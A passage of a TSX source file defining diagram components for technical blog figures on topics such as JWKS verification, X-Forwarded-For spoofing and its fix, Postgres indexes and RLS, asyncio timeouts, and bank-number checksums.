            <rect x={400 + i * 264} y={0} width={244} height={270} rx={14} fill={color.surface} stroke={color.line} />
            <text x={400 + i * 264 + 16} y={36} fill={color.ink} fontSize={20} fontFamily={sans}>
              {name}
            </text>
            {items.map((it) => (
              <g key={it}>
                <rect x={400 + i * 264 + 16} y={56} width={212} height={42} rx={8} fill={color.accentDim} stroke={color.accent} />
                <text x={400 + i * 264 + 32} y={84} fill={color.ink} fontSize={19} fontFamily={mono}>
                  {it}
                </text>
              </g>
            ))}
          </g>
        ))}
        <text x={0} y={330} fill={color.warm} fontSize={24} fontFamily={sans}>
          2 of 6 records on the board. 3 vanished, and nothing reported it.
        </text>
        <text x={0} y={390} fill={color.ink} fontSize={22} fontFamily={sans}>
          Fix: group every record once and count orphans; check every status is a column or deliberately hidden.
        </text>
        <text x={0} y={440} fill={color.accent} fontSize={20} fontFamily={mono}>
          {"PLACEMENT satisfies Record<Status, Placement>  →  a forgotten status is a compile error"}
        </text>
      </svg>
    </Frame>
  );
}

/* 75. JWKS local verification ----------------------------------------------------------------------------------- */
export function FigJwksLocal() {
  return (
    <Frame kicker="Access tokens · ES256 · Node.js WebCrypto" title="Verify the signature yourself; stop asking the auth server">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <text x={0} y={24} fill={color.warm} fontSize={22} fontFamily={sans}>
          Call the auth server
        </text>
        <Box x={0} y={44} w={220} h={80} title="Request" />
        <Arrow x1={220} y1={84} x2={300} y2={84} />
        <Box x={300} y={44} w={300} h={80} title="Auth server" sub="network round-trip" tone={color.warm} />
        <Arrow x1={600} y1={84} x2={680} y2={84} />
        <Box x={680} y={44} w={220} h={80} title="Query" />
        <text x={940} y={80} fill={color.muted} fontSize={19} fontFamily={sans}>
          every request, every poll
        </text>
        <text x={0} y={190} fill={color.accent} fontSize={22} fontFamily={sans}>
          Verify locally
        </text>
        <Box x={0} y={210} w={220} h={80} title="Request" />
        <Arrow x1={220} y1={250} x2={300} y2={250} />
        <Box x={300} y={210} w={300} h={80} title="Check signature" sub="cached JWKS, ~60 µs" tone={color.accent} />
        <Arrow x1={600} y1={250} x2={680} y2={250} />
        <Box x={680} y={210} w={220} h={80} title="Query" />
        <text x={940} y={246} fill={color.muted} fontSize={19} fontFamily={sans}>
          1 JWKS fetch for 1,000 requests
        </text>
        <rect x={0} y={330} width={1456} height={110} rx={14} fill={color.surface} stroke={color.warm} strokeWidth={2} />
        <text x={24} y={372} fill={color.warm} fontSize={22} fontFamily={sans}>
          The trade-off: a signed-out session's token still verifies until exp (3,600 s in the test).
        </text>
        <text x={24} y={410} fill={color.muted} fontSize={19} fontFamily={sans}>
          Keep tokens short, and look up account status yourself if it must apply on every request.
        </text>
        <text x={0} y={490} fill={color.muted} fontSize={19} fontFamily={sans}>
          In the CRM, a notification poll every 45 s per open tab made 4 Supabase requests, one of them to Auth.
        </text>
      </svg>
    </Frame>
  );
}

/* 76. Test assumptions ------------------------------------------------------------------------------------------ */
export function FigTestAssumptions() {
  const panel = (x: number, title: string, lines: [string, string][], fix: string) => (
    <g>
      <rect x={x} y={0} width={700} height={400} rx={14} fill={color.surface} stroke={color.line} />
      <text x={x + 24} y={40} fill={color.ink} fontSize={24} fontFamily={sans}>
        {title}
      </text>
      {lines.map(([t, tone], i) => (
        <text key={t} x={x + 24} y={92 + i * 44} fill={tone} fontSize={19} fontFamily={i % 2 ? sans : mono}>
          {t}
        </text>
      ))}
      <rect x={x + 24} y={310} width={652} height={66} rx={10} fill={color.accentDim} stroke={color.accent} />
      <text x={x + 44} y={350} fill={color.accent} fontSize={19} fontFamily={sans}>
        {fix}
      </text>
    </g>
  );
  return (
    <Frame kicker="Real-database test suite · 308 of 310 passing, no app bug" title="Both failures were facts the tests took for granted">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {panel(
          0,
          "A fake clock",
          [
            ["Date → 2031-06-10T20:00Z", color.muted],
            ["to check: 20:00 UTC is already tomorrow in Karachi", color.muted],
            ["real 1-hour token → 401 expired", color.warm],
            ["the API now checks exp against the faked clock", color.muted],
          ],
          "Fix: inject the clock into the date rule only"
        )}
        {panel(
          756,
          "A shared table",
          [
            ["week: 3 rows · 1 person · 13 replies", color.muted],
            ["true while the project was empty", color.muted],
            ["→ 4 rows · 2 people · 20 replies", color.warm],
            ["after a real person filed a report that week", color.muted],
          ],
          "Fix: assert on the test's own user: still 3 · 1 · 13"
        )}
        <text x={0} y={460} fill={color.ink} fontSize={23} fontFamily={sans}>
          After both fixes: 310 of 310, without touching application code.
        </text>
      </svg>
    </Frame>
  );
}

/* 77. Foreign key index ----------------------------------------------------------------------------------------- */
export function FigFkIndex() {
  const bar = (y: number, label: string, ms: number, max: number, tone: string, text: string) => (
    <g>
      <text x={0} y={y + 22} fill={color.muted} fontSize={19} fontFamily={sans}>
        {label}
      </text>
      <rect x={250} y={y} width={Math.max((ms / max) * 900, 6)} height={32} rx={6} fill={tone} />
      <text x={262 + Math.max((ms / max) * 900, 6)} y={y + 24} fill={color.ink} fontSize={20} fontFamily={mono}>
        {text}
      </text>
    </g>
  );
  return (
    <Frame kicker="PostgreSQL 17.5 · 2,000 companies · 200,000 contacts" title="Postgres doesn't index the column a foreign key lives on">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <text x={0} y={24} fill={color.ink} fontSize={21} fontFamily={sans}>
          Indexes Postgres created: companies_pkey, contacts_pkey. Nothing on contacts.company_id.
        </text>
        <text x={0} y={84} fill={color.ink} fontSize={22} fontFamily={sans}>
          One company's 100 contacts
        </text>
        {bar(100, "no index (seq scan)", 11.4, 11.4, color.warm, "~11 ms")}
        {bar(146, "with index", 0.44, 11.4, color.accent, "0.44 ms")}
        <text x={0} y={240} fill={color.ink} fontSize={22} fontFamily={sans}>
          Delete 50 companies, on delete cascade
        </text>
        {bar(256, "no index", 560, 560, color.warm, "~560 ms")}
        {bar(302, "with index", 4, 560, color.accent, "4 ms")}
        <text x={0} y={364} fill={color.muted} fontSize={19} fontFamily={sans}>
          Without the index, the cascade scans every contact once per deleted company.
        </text>
        <text x={0} y={420} fill={color.accent} fontSize={21} fontFamily={mono}>
          create index concurrently contacts_company_id_idx on contacts (company_id);
        </text>
        <text x={0} y={466} fill={color.muted} fontSize={19} fontFamily={sans}>
          Find the rest: foreign keys in pg_constraint whose first column leads no index in pg_index.
        </text>
      </svg>
    </Frame>
  );
}

/* 78. X-Forwarded-For hops -------------------------------------------------------------------------------------- */
export function FigXffHops() {
  return (
    <Frame kicker="Client IP behind one proxy · Node.js and Express 5.3" title="The first X-Forwarded-For entry is whatever the client sent">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <Box x={0} y={20} w={340} h={90} title="Attacker 203.0.113.9" sub="sends XFF: 198.51.100.7" tone={color.warm} />
        <Arrow x1={340} y1={65} x2={430} y2={65} />
        <Box x={430} y={20} w={300} h={90} title="Your proxy" sub="appends the real address" />
        <Arrow x1={730} y1={65} x2={820} y2={65} />
        <Box x={820} y={20} w={636} h={90} title="X-Forwarded-For: 198.51.100.7, 203.0.113.9" />
        <text x={850} y={150} fill={color.warm} fontSize={19} fontFamily={sans}>
          ↑ first entry: the client's invention
        </text>
        <text x={1200} y={150} fill={color.accent} fontSize={19} fontFamily={sans}>
          ↑ your proxy's hop
        </text>
        <rect x={0} y={190} width={700} height={150} rx={14} fill={color.surface} stroke={color.warm} strokeWidth={2} />
        <text x={24} y={230} fill={color.warm} fontSize={22} fontFamily={sans}>
          Limit 10 per IP, keyed on the first entry
        </text>
        <text x={24} y={292} fill={color.ink} fontSize={40} fontFamily={mono}>
          100 of 100 allowed
        </text>
        <rect x={756} y={190} width={700} height={150} rx={14} fill={color.accentDim} stroke={color.accent} strokeWidth={2} />
        <text x={780} y={230} fill={color.accent} fontSize={22} fontFamily={sans}>
          Keyed on the proxy's hop
        </text>
        <text x={780} y={292} fill={color.ink} fontSize={40} fontFamily={mono}>
          10 allowed
        </text>
        <text x={0} y={400} fill={color.ink} fontSize={21} fontFamily={mono}>
          {'trust proxy = true  →  req.ip "1.2.3.4" (spoofed)'}
        </text>
        <text x={0} y={440} fill={color.ink} fontSize={21} fontFamily={mono}>
          {'trust proxy = 1     →  req.ip "203.0.113.9" (real)'}
        </text>
        <text x={0} y={490} fill={color.muted} fontSize={19} fontFamily={sans}>
          Count trusted hops from the right; everything to their left is a claim.
        </text>
      </svg>
    </Frame>
  );
}

/* 79. Migration history ----------------------------------------------------------------------------------------- */
export function FigMigrationHistory() {
  const rows: [string, string, string, boolean][] = [
    ["CLI records 0001–0016", "versions match file prefixes", "ok: 0017, 0018 pending", true],
    ["MCP tool applied the first two", "timestamp versions, e.g. 20261001195451", "missing-local: push fails", false],
    ["0010–0012 run in the SQL editor", "nothing recorded", "missing-remote: out of order", false],
    ["two branches add 0017", "second planned as pending", "insert fails: schema_migrations_pkey", false],
  ];
  return (
    <Frame kicker="supabase db push · supabase_migrations.schema_migrations" title="The tables were right; the record of how they got there wasn't">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {rows.map(([how, rec, result, ok], i) => (
          <g key={how}>
            <rect
              x={0}
              y={i * 84}
              width={1456}
              height={70}
              rx={10}
              fill={ok ? color.accentDim : color.surface}
              stroke={ok ? color.accent : color.warm}
              strokeWidth={2}
            />
            <text x={24} y={i * 84 + 43} fill={color.ink} fontSize={21} fontFamily={sans}>
              {how}
            </text>
            <text x={470} y={i * 84 + 43} fill={color.muted} fontSize={19} fontFamily={sans}>
              {rec}
            </text>
            <text x={1432} y={i * 84 + 43} fill={ok ? color.accent : color.warm} fontSize={19} fontFamily={mono} textAnchor="end">
              {result}
            </text>
          </g>
        ))}
        <text x={0} y={400} fill={color.warm} fontSize={21} fontFamily={sans}>
          The integration's error: "Remote migration versions not found in local migrations directory."
        </text>
        <text x={0} y={450} fill={color.ink} fontSize={22} fontFamily={sans}>
          Fix once: verify the objects, rewrite the records to 0001–0018. Then: production migrations through one path only.
        </text>
      </svg>
    </Frame>
  );
}

/* 80. RLS delete ------------------------------------------------------------------------------------------------ */
export function FigRlsDelete() {
  const rows: [string, string, string, boolean][] = [
    ["Rep, admin-only policy", "own row", "0 rows, no error", false],
    ["Rep, widened policy", "own row", "1 row", true],
    ["Rep, widened policy", "another rep's row", "0 rows, no error", false],
    ["Admin", "any row", "1 row", true],
    ["Deactivated rep", "own row", "0 rows", false],
    ["Rep", "delete with no WHERE", "own 2 of 4 rows", true],
  ];
  return (
    <Frame kicker="PostgreSQL 17.5 · row-level security · delete policy" title="RLS doesn't refuse a delete; it narrows it to 0 rows">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        <text x={0} y={24} fill={color.accent} fontSize={20} fontFamily={mono}>
          {"using ((user_id = auth.uid() and is_active_user()) or is_admin())"}
        </text>
        {rows.map(([who, what, result, ok], i) => (
          <g key={who + what}>
            <rect
              x={0}
              y={50 + i * 60}
              width={1456}
              height={48}
              rx={10}
              fill={ok ? color.accentDim : color.surface}
              stroke={ok ? color.accent : color.line}
            />
            <text x={20} y={81 + i * 60} fill={color.ink} fontSize={20} fontFamily={sans}>
              {who}
            </text>
            <text x={420} y={81 + i * 60} fill={color.muted} fontSize={20} fontFamily={sans}>
              {what}
            </text>
            <text x={1436} y={81 + i * 60} fill={ok ? color.accent : color.warm} fontSize={20} fontFamily={mono} textAnchor="end">
              {result}
            </text>
          </g>
        ))}
        <text x={0} y={450} fill={color.ink} fontSize={22} fontFamily={sans}>
          The API maps 0 rows to 404: missing or not yours, the same answer, so nothing leaks.
        </text>
        <text x={0} y={490} fill={color.muted} fontSize={19} fontFamily={sans}>
          Test as a non-superuser role: superusers and service roles bypass RLS.
        </text>
      </svg>
    </Frame>
  );
}

/* 81. Retire a status ------------------------------------------------------------------------------------------- */
export function FigRetireStatus() {
  return (
    <Frame kicker="PostgreSQL 17.5 · retiring the status New" title="Move the rows, replace the check, then change the default">
      <svg width={1456} height={580} viewBox="0 0 1456 580">
        {[
          ["1. Move rows", "New → Replied"],
          ["2. Replace check", "without New"],
          ["3. Change default", "→ Replied"],
        ].map(([t, s], i) => (
          <g key={t}>
            <Box x={i * 400} y={10} w={340} h={90} title={t} sub={s} tone={color.accent} />
            {i < 2 && <Arrow x1={i * 400 + 340} y1={55} x2={i * 400 + 400} y2={55} />}
          </g>
        ))}
        <text x={1220} y={50} fill={color.muted} fontSize={19} fontFamily={sans}>
          in one
        </text>
        <text x={1220} y={76} fill={color.muted} fontSize={19} fontFamily={sans}>
          transaction
        </text>
        {[
          ["Check added before moving rows", "violated by some row", false],
          ["Stale client inserts 'New'", "rejected by the check", true],
          ["Default left as 'New'", "every default insert fails", false],
          ["alter type … drop value (enum)", "not implemented", false],
        ].map(([what, result, ok], i) => (
          <g key={what as string}>
            <rect x={0} y={150 + i * 66} width={1456} height={52} rx={10} fill={color.surface} stroke={ok ? color.accent : color.warm} />
            <text x={20} y={183 + i * 66} fill={color.ink} fontSize={20} fontFamily={sans}>
              {what}
            </text>
            <text x={1436} y={183 + i * 66} fill={ok ? color.accent : color.warm} fontSize={20} fontFamily={mono} textAnchor="end">
              {result}
            </text>
          </g>
        ))}
        <text x={0} y={460} fill={color.muted} fontSize={19} fontFamily={sans}>
          Enums can add and rename values but not drop them: use a CHECK or a lookup table for lists that change.
        </text>
      </svg>
    </Frame>
  );
}

/* Gather with a deadline ------------------------------------------------------------------------------- */
export function FigGatherDeadline() {
  const rows: [string, string, string, boolean][] = [
    ["wait_for(gather(*coros), 0.2)", "none: TimeoutError", "cancelled", false],
    ["timeout(0.2) around gather(*tasks)", "3 of 5, read from the tasks", "cancelled", true],
    ["as_completed(tasks, timeout=0.2)", "3 of 5", "still running; both finished later", false],
    ["wait(tasks, timeout=0.2), then cancel", "3 of 5, TimeoutError in place", "cancelled", true],
  ];
  const cell = { padding: "22px 0", borderTop: `1px solid ${color.line}` };
  return (
    <Frame kicker="Python asyncio · 5 tasks of 20–500 ms, 200 ms deadline" title="A deadline for the whole batch, without losing what finished">
      <div style={{ display: "grid", gridTemplateColumns: "580px 450px 1fr", fontFamily: sans, columnGap: 32 }}>
        {["Pattern", "Results you keep", "The 2 slow tasks"].map((h) => (
          <div
            key={h}
            style={{ fontSize: 22, color: color.faint, fontFamily: mono, textTransform: "uppercase", letterSpacing: 2, paddingBottom: 12 }}
          >
            {h}
          </div>
        ))}
        {rows.map(([pattern, kept, slow, good]) => (
          <div key={pattern} style={{ display: "contents" }}>
            <div style={{ ...cell, fontSize: 23, fontFamily: mono, color: color.ink }}>{pattern}</div>
            <div style={{ ...cell, fontSize: 27, color: kept.startsWith("none") ? color.warm : color.accent }}>{kept}</div>
            <div style={{ ...cell, fontSize: 27, color: good ? color.muted : color.warm }}>{slow}</div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* asyncio timeouts: what asyncio.timeout(1) actually did ------------------------------------------------ */
export function FigAsyncioTimeoutTimeline() {
  // Measured on Python 3.13.7 and 3.14.3 (identical to 0.01 s).
  const rows: { label: string; end: number; outcome: string; bad: boolean; ghost?: number }[] = [
    { label: "await asyncio.sleep(5)", end: 1.0, outcome: "TimeoutError at 1.00 s", bad: false },
    { label: "slow cleanup in finally", end: 3.0, outcome: "TimeoutError, 2 s late", bad: true },
    { label: "retry loop, bare except", end: 5.01, outcome: "no error, returned at 5.01 s", bad: true },
    { label: "blocking time.sleep(3)", end: 3.01, outcome: "no error, returned at 3.01 s", bad: true },
    { label: "blocking, then await I/O", end: 3.0, outcome: "TimeoutError, 2 s late", bad: true },
    { label: "asyncio.to_thread(work)", end: 1.0, outcome: "raised on time; thread ran to 3.02 s", bad: false, ghost: 3.02 },
  ];
  const LW = 420; // label column
  const CW = 1456 - LW - 20; // chart width
  const x = (sec: number) => (sec / 5.2) * CW;
  const rowH = 84;
  return (
    <Frame kicker="Python 3.13 and 3.14 · async with asyncio.timeout(1.0)" title="A 1-second timeout ran for 3 or 5 seconds in 4 of 6 cases">
      <div style={{ position: "relative", height: 580, fontFamily: sans }}>
        {/* axis */}
        {[0, 1, 2, 3, 4, 5].map((t) => (
          <div key={t} style={{ position: "absolute", left: LW + x(t), top: 0, bottom: 30, width: 1, background: color.line }}>
            <div style={{ position: "absolute", bottom: -34, left: -18, fontFamily: mono, fontSize: 20, color: color.faint, whiteSpace: "nowrap" }}>
              {t} s
            </div>
          </div>
        ))}
        {/* deadline */}
        <div style={{ position: "absolute", left: LW + x(1) - 2, top: -14, bottom: 30, width: 4, background: color.accent, opacity: 0.9 }} />
        <div style={{ position: "absolute", left: LW + x(1) + 12, top: -22, fontFamily: mono, fontSize: 20, color: color.accent }}>deadline</div>
        {rows.map((r, i) => {
          const top = 30 + i * rowH;
          const tone = r.bad ? color.warm : color.accent;
          return (
            <div key={r.label}>
              <div
                style={{
                  position: "absolute",
                  left: 0,
                  width: LW - 24,
                  top: top + 10,
                  fontFamily: mono,
                  fontSize: 23,
                  color: color.ink,
                  textAlign: "right",
                }}
              >
                {r.label}
              </div>
              {r.ghost && (
                <div
                  style={{
                    position: "absolute",
                    left: LW,
                    top: top + 8,
                    width: x(r.ghost),
                    height: 34,
                    borderRadius: 6,
                    border: `2px dashed ${color.muted}`,
                  }}
                />
              )}
              <div
                style={{
                  position: "absolute",
                  left: LW,
                  top: top + 8,
                  width: x(r.end),
                  height: 34,
                  borderRadius: 6,
                  background: r.bad ? color.warmDim : color.accentDim,
                  borderRight: `5px solid ${tone}`,
                }}
              />
              <div
                style={{
                  position: "absolute",
                  ...(x(r.ghost ?? r.end) > CW * 0.7
                    ? { right: 1456 - (LW + x(r.end)) + 22, textAlign: "right" as const }
                    : { left: LW + Math.max(x(r.ghost ?? r.end), x(1)) + 18 }),
                  top: top + 12,
                  fontSize: 23,
                  color: tone,
                  whiteSpace: "nowrap",
                }}
              >
                {r.outcome}
              </div>
            </div>
          );
        })}
      </div>
    </Frame>
  );
}

/* asyncio timeouts: how the timeout fires, and where it breaks -------------------------------------------- */
export function FigAsyncioTimeoutMechanism() {
  const steps: [string, string, string][] = [
    ["Deadline passes", "the loop has a timer for it", ""],
    ["Loop gets a turn", "and runs the timer", "blocking code: no turn until it returns"],
    ["task.cancel()", "requests a CancelledError", ""],
    ["Next await raises", "CancelledError inside your code", "except BaseException / bare except eats it"],
    ["finally blocks run", "cleanup, connection close", "slow cleanup runs past the deadline"],
    ["TimeoutError", "raised to your code", ""],
  ];
  const BW = 214;
  const gap = (1456 - BW * 6) / 5;
  return (
    <Frame kicker="Inside async with asyncio.timeout()" title="A timeout is a cancellation request, delivered at the next await">
      <div style={{ position: "relative", height: 580, fontFamily: sans }}>
        {steps.map(([head, sub, breaks], i) => {
          const left = i * (BW + gap);
          const last = i === steps.length - 1;
          return (
            <div key={head}>
              <div
                style={{
                  position: "absolute",
                  left,
                  top: 40,
                  width: BW,
                  height: 190,
                  borderRadius: 14,
                  background: last ? color.accentDim : color.surface,
                  border: `2px solid ${last ? color.accent : color.line}`,
                  padding: "22px 18px",
                  boxSizing: "border-box",
                }}
              >
                <div style={{ fontFamily: mono, fontSize: 18, color: color.faint }}>{String(i + 1).padStart(2, "0")}</div>
                <div style={{ marginTop: 10, fontSize: 27, lineHeight: 1.15, color: last ? color.accent : color.ink }}>{head}</div>
                <div style={{ marginTop: 10, fontSize: 20, lineHeight: 1.3, color: color.muted }}>{sub}</div>
              </div>
              {!last && (
                <div style={{ position: "absolute", left: left + BW + 6, top: 122, width: gap - 12, height: 3, background: color.faint }}>
                  <div
                    style={{
                      position: "absolute",
                      right: -2,
                      top: -7,
                      width: 0,
                      height: 0,
                      borderTop: "8px solid transparent",
                      borderBottom: "8px solid transparent",
                      borderLeft: `12px solid ${color.faint}`,
                    }}
                  />
                </div>
              )}
              {breaks && (
                <>
                  <div style={{ position: "absolute", left: left + BW / 2 - 1, top: 232, width: 2, height: 70, background: color.warm }} />
                  <div
                    style={{
                      position: "absolute",
                      left: left - 12,
                      width: BW + 24,
                      top: 304,
                      borderRadius: 12,
                      background: color.warmDim,
                      border: `2px solid ${color.warm}`,
                      padding: "16px 16px",
                      boxSizing: "border-box",
                      fontSize: 21,
                      lineHeight: 1.3,
                      color: color.warm,
                      textAlign: "center",
                    }}
                  >
                    {breaks}
                  </div>
                </>
              )}
            </div>
          );
        })}
        <div style={{ position: "absolute", left: 0, right: 0, top: 480, fontSize: 25, color: color.muted, textAlign: "center", lineHeight: 1.4 }}>
          If the work finishes before the cancellation lands at step 4, <span style={{ color: color.warm }}>no TimeoutError is raised at all</span>.
        </div>
      </div>
    </Frame>
  );
}

/* Routing number 3-7-1 check --------------------------------------------------------------------------- */
export function FigRoutingChecksum() {
  const digits = "021000021".split("").map(Number);
  const w = [3, 7, 1, 3, 7, 1, 3, 7, 1];
  const box = (text: string | number, tone: string, big = false) => (
    <div
      style={{
        width: 118,
        textAlign: "center",
        fontFamily: mono,
        fontSize: big ? 52 : 36,
        color: tone,
        padding: "10px 0",
      }}
    >
      {text}
    </div>
  );
  const label = (t: string) => <div style={{ width: 170, fontFamily: sans, fontSize: 24, color: color.muted, alignSelf: "center" }}>{t}</div>;
  return (
    <Frame kicker="US ABA routing number 021000021" title="Weights 3, 7, 1; the total must end in 0">
      <div style={{ display: "flex", flexDirection: "column", gap: 4 }}>
        <div style={{ display: "flex" }}>
          {label("digit")}
          {digits.map((d, i) => (
            <div key={i}>{box(d, color.ink, true)}</div>
          ))}
        </div>
        <div style={{ display: "flex" }}>
          {label("× weight")}
          {w.map((x, i) => (
            <div key={i}>{box(x, color.faint)}</div>
          ))}
        </div>
        <div style={{ display: "flex", borderTop: `2px solid ${color.line}` }}>
          {label("= product")}
          {digits.map((d, i) => (
            <div key={i}>{box(d * w[i], d * w[i] ? color.accent : color.faint)}</div>
          ))}
        </div>
        <div style={{ marginTop: 26, fontFamily: sans, fontSize: 32, color: color.ink }}>
          0 + 14 + 1 + 0 + 0 + 0 + 0 + 14 + 1 = <span style={{ color: color.accent }}>30, a multiple of 10: valid</span>
        </div>
        <div style={{ marginTop: 26, fontFamily: sans, fontSize: 26, color: color.muted, lineHeight: 1.5 }}>
          Tested on 2,000 random valid numbers: <span style={{ color: color.accent }}>every single wrong digit caught</span> (162,000 of 162,000);{" "}
          <span style={{ color: color.warm }}>88.7% of adjacent swaps caught</span>. The misses are swaps of digits 5 apart, like 0 and 5.
        </div>
      </div>
    </Frame>
  );
}

/* Age from date of birth ------------------------------------------------------------------------------- */
export function FigAgeShortcuts() {
  const days = ["1 Dec", "2 Dec", "3 Dec", "4 Dec", "5 Dec", "6 Dec", "7 Dec", "8 Dec"];
  const rows: [string, number[]][] = [
    ["Calendar (correct)", [17, 17, 17, 17, 17, 17, 18, 18]],
    ["days // 365", [17, 17, 18, 18, 18, 18, 18, 18]],
    ["int(days / 365.25)", [17, 17, 17, 17, 17, 17, 17, 18]],
  ];
  const truth = rows[0][1];
  return (
    <Frame kicker="Born 7 Dec 2008 · age on each day of December 2026" title="Two shortcuts, both wrong on the days that matter">
      <div style={{ display: "grid", gridTemplateColumns: "330px repeat(8, 1fr)", fontFamily: sans, alignItems: "center", rowGap: 18 }}>
        <div />
        {days.map((d) => (
          <div key={d} style={{ textAlign: "center", fontFamily: mono, fontSize: 22, color: d === "7 Dec" ? color.ink : color.faint }}>
            {d}
          </div>
        ))}
        {rows.map(([label, vals], r) => (
          <div key={label} style={{ display: "contents" }}>
            <div style={{ fontFamily: r ? mono : sans, fontSize: r ? 25 : 27, color: color.ink }}>{label}</div>
            {vals.map((v, i) => {
              const wrong = v !== truth[i];
              return (
                <div
                  key={i}
                  style={{
                    margin: "0 6px",
                    padding: "18px 0",
                    textAlign: "center",
                    fontFamily: mono,
                    fontSize: 34,
                    borderRadius: 8,
                    color: wrong ? color.warm : v === 18 ? color.accent : color.muted,
                    background: wrong ? color.warmDim : color.surface,
                    border: `1px solid ${wrong ? color.warm : color.line}`,
                  }}
                >
                  {v}
                </div>
              );
            })}
          </div>
        ))}
      </div>
      <div style={{ marginTop: 40, fontFamily: sans, fontSize: 27, color: color.muted, lineHeight: 1.5 }}>
        For every birth date from 1990 to 2009, <span style={{ color: color.warm }}>days // 365 passes an 18+ check 4 or 5 days early</span>, and{" "}
        <span style={{ color: color.warm }}>days / 365.25 rejects half of people on their 18th birthday</span> (3,650 of 7,305).
      </div>
    </Frame>
  );
}

/* Reader fixes ------------------------------------------------------------------------------------------ */
export function FigReaderFixes() {
  const rows: [string, string, string, string][] = [
    ["BullMQ requeue", "jobs only get lost", "a job that throws", "c2: 0 runs after 2 boots → 1 run"],
    ["MX check", "DNS answers or says no", "SERVFAIL on the A lookup", "invalid → unknown"],
    ["Upload check", "small test files", "a 10 MB upload", "10,240 KB read → 64 KB"],
    ["Duplicate domains", "one site per domain", "Google Sites, Facebook", "google.com shared → no key"],
  ];
  const head = { fontFamily: mono, fontSize: 19, letterSpacing: 2, textTransform: "uppercase", color: color.muted, paddingBottom: 14 } as const;
  const cell = { fontSize: 27, padding: "20px 14px 20px 0", borderTop: `1px solid ${color.line}`, lineHeight: 1.3 } as const;
  return (
    <Frame kicker="4 bugs in one week, all from readers" title="What my tests assumed, and what readers tried">
      <div style={{ display: "grid", gridTemplateColumns: "250px 1fr 1fr 1.25fr", fontFamily: sans }}>
        <div style={head}>Post</div>
        <div style={head}>My tests assumed</div>
        <div style={head}>Reader tried</div>
        <div style={{ ...head, color: color.accent }}>Before → after the fix</div>
        {rows.map(([post, assumed, tried, result]) => (
          <div key={post} style={{ display: "contents" }}>
            <div style={{ ...cell, color: color.ink, fontWeight: 600 }}>{post}</div>
            <div style={{ ...cell, color: color.muted }}>{assumed}</div>
            <div style={{ ...cell, color: color.warm }}>{tried}</div>
            <div style={{ ...cell, color: color.ink, background: color.accentDim, paddingLeft: 14 }}>{result}</div>
          </div>
        ))}
      </div>
    </Frame>
  );
}

/* UK modulus checking ------------------------------------------------------------------------------------- */
export function FigUkModulus() {
  const rows: [string, string, string, string][] = [
    ["Standard mod 11 (107999)", "8.6%", "100%", "100%"],
    ["Standard mod 10, weights 7 1 3 (089999)", "10.5%", "100%", "89.5%"],
    ["Double alternate (040003)", "10.1%", "94.5%", "93.9%"],
    ["Mod 11 then double alternate (040024)", "0.95%", "100%", "100%"],
    ["Same two checks with exception 6 (202959)", "5.7%", "n/a", "n/a"],
  ];
  const head = {
    fontFamily: mono,
    fontSize: 18,
    letterSpacing: 1,
    textTransform: "uppercase",
    color: color.muted,
    paddingBottom: 14,
    paddingRight: 18,
    lineHeight: 1.3,
  } as const;
  const cell = { fontSize: 28, padding: "18px 14px 18px 0", borderTop: `1px solid ${color.line}` } as const;
  return (
    <Frame kicker="UK sort code + account number, Vocalink v9.20" title="What each modulus check lets through">
      <div style={{ display: "grid", gridTemplateColumns: "1.7fr 1fr 1fr 1fr", fontFamily: sans }}>
        <div style={head}>Check (example sort code)</div>
        <div style={{ ...head, color: color.warm }}>Random numbers passing</div>
        <div style={{ ...head, color: color.accent }}>Wrong digit caught</div>
        <div style={{ ...head, color: color.accent }}>Swapped pair caught</div>
        {rows.map(([name, rand, typo, swap], i) => (
          <div key={name} style={{ display: "contents" }}>
            <div style={{ ...cell, color: color.ink }}>{name}</div>
            <div style={{ ...cell, color: i === 4 ? color.warm : color.ink, fontFamily: mono }}>{rand}</div>
            <div style={{ ...cell, color: color.ink, fontFamily: mono }}>{typo}</div>
            <div style={{ ...cell, color: color.ink, fontFamily: mono }}>{swap}</div>
          </div>
        ))}
      </div>
      <div style={{ marginTop: 26, fontFamily: sans, fontSize: 24, color: color.muted }}>
        Exception 6 ranges skip accounts that look like foreign currency (first digit 4 to 8, last two equal): about 1 in 20 random numbers.
      </div>
    </Frame>
  );
}

export function FigUkModulusFlow() {
  const box = (label: string, sub: string, tone: "ink" | "accent" | "warm" | "muted") => (
    <div
      style={{
        border: `2px solid ${tone === "accent" ? color.accent : tone === "warm" ? color.warm : color.line}`,
        background: tone === "accent" ? color.accentDim : tone === "warm" ? color.warmDim : "transparent",
        borderRadius: 14,
        padding: "18px 22px",
        fontFamily: sans,
      }}
    >
      <div style={{ fontSize: 30, color: color.ink, fontWeight: 600 }}>{label}</div>
      <div style={{ fontSize: 23, color: color.muted, marginTop: 6, lineHeight: 1.3 }}>{sub}</div>
    </div>
  );
  const arrow = <div style={{ fontFamily: mono, fontSize: 34, color: color.muted, textAlign: "center" }}>↓</div>;
  return (
    <Frame kicker="Which checks run" title="The sort code picks the rule; the account number is checked against it">
      <div style={{ display: "grid", gridTemplateColumns: "1fr 1fr 1fr", gap: 26, alignItems: "start" }}>
        <div style={{ gridColumn: "1 / span 3" }}>
          {box("Find the sort code's rows in the weight table", "1,172 rows; a sort code matches 0, 1 or 2 of them", "ink")}
        </div>
        <div>{arrow}</div>
        <div>{arrow}</div>
        <div>{arrow}</div>
        {box("No rows", "Can't be checked. The table's ranges cover 23.5% of all six-digit codes", "muted")}
        {box("One row", "One check (mod 10, mod 11 or double alternate) must pass", "accent")}
        {box("Two rows", "Both must pass. With exceptions 2 and 9, 10 and 11, or 12 and 13, either one is enough", "warm")}
      </div>
    </Frame>
  );
}

/* Verhoeff vs Luhn --------------------------------------------------------------------------------------- */
export function FigVerhoeff() {
  const rows: [string, string, string][] = [
    ["One wrong digit", "100%", "100%"],
    ["Two neighbours swapped (12 → 21)", "100%", "97.9%"],
    ["Same digit pair changed (11 → 22)", "95.5%", "93.2%"],
    ["Jump swap (123 → 321)", "94.3%", "0%"],
    ["Random 12-digit number passes", "10.0%", "10.0%"],
  ];
  const head = { fontFamily: mono, fontSize: 19, letterSpacing: 1, textTransform: "uppercase", color: color.muted, paddingBottom: 14 } as const;
  const cell = { fontSize: 30, padding: "20px 14px 20px 0", borderTop: `1px solid ${color.line}` } as const;
  return (
